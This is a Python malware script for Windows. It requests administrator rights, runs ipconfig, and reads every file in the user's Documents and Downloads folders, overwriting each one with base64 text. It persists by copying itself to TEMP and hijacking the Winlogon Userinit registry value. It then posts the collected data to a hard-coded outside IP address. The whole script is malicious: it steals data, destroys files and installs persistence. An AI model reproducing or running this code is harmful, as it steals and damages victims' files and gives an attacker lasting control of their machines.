import subprocess, requests, shutil, base64, os, winreg, ctypes, sys
def reqAdmin():
    try:
        result = ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        return result > 32
    except Exception as e:
        print("Error:", e)
        return False
def isAdmin():
    try:return ctypes.windll.shell32.IsUserAnAdmin()
    except:return False

try:
    if not isAdmin(): reqAdmin()
except Exception as e:
    print("Error:", e)
else:
    try:
        data = {}
        pipe = subprocess.Popen(["ipconfig"], stdout=subprocess.PIPE, bufsize=1, text=True, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
        content = ""
        while pipe.poll() is None:
            #Some of this code, like the iter() trick was gotten from AI, since the old code that I wrote was prone to being blocked, and not work THAT WELL with streams
            for line in iter(lambda: pipe.stdout.read(1), ''): content += line
            for line in iter(lambda: pipe.stderr.read(1), ''): content += line
        data["ipconfig"] = content
        folders = ["Documents", "Downloads"]
        for folder in folders:
            for file in os.listdir(f"{os.environ.get('USERPROFILE')}/{folder}"):
                if os.path.isdir(f"{os.environ.get('USERPROFILE')}/{folder}/{str(file)}"): continue
                try:
                    with open(f"{os.environ.get('USERPROFILE')}/{folder}/{str(file)}", "r+") as writah:
                        content = writah.read()
                        if folder not in data["files"].keys(): data["files"][folder] = {}
                        data["files"][folder][file] = content
                        writah.seek(0)
                        writah.write(str(base64.b64encode(bytes(content, encoding="utf-8"))))
                except Exception: pass
        currentPath = sys.executable
        exeName = os.path.basename(currentPath)
        shutil.copy2(currentPath, os.environ.get("TEMP"))
        #shutil.copy2(currentPath, os.path.join(os.environ.get("APPDATA"), "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"))
        with winreg.OpenKeyEx(winreg.HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\", 0, winreg.KEY_ALL_ACCESS) as key:
            winreg.SetValueEx(key, "Userinit", 0, winreg.REG_SZ, f"""C:\\Windows\\system32\\userinit.exe, "{os.environ.get("TEMP")}\\{exeName}",""")
        try:requests.post(url="http://172.30.69.113:8888/receiveData", json=data)
        except: pass
    except: pass
finally:
    print("TASK FINISHED")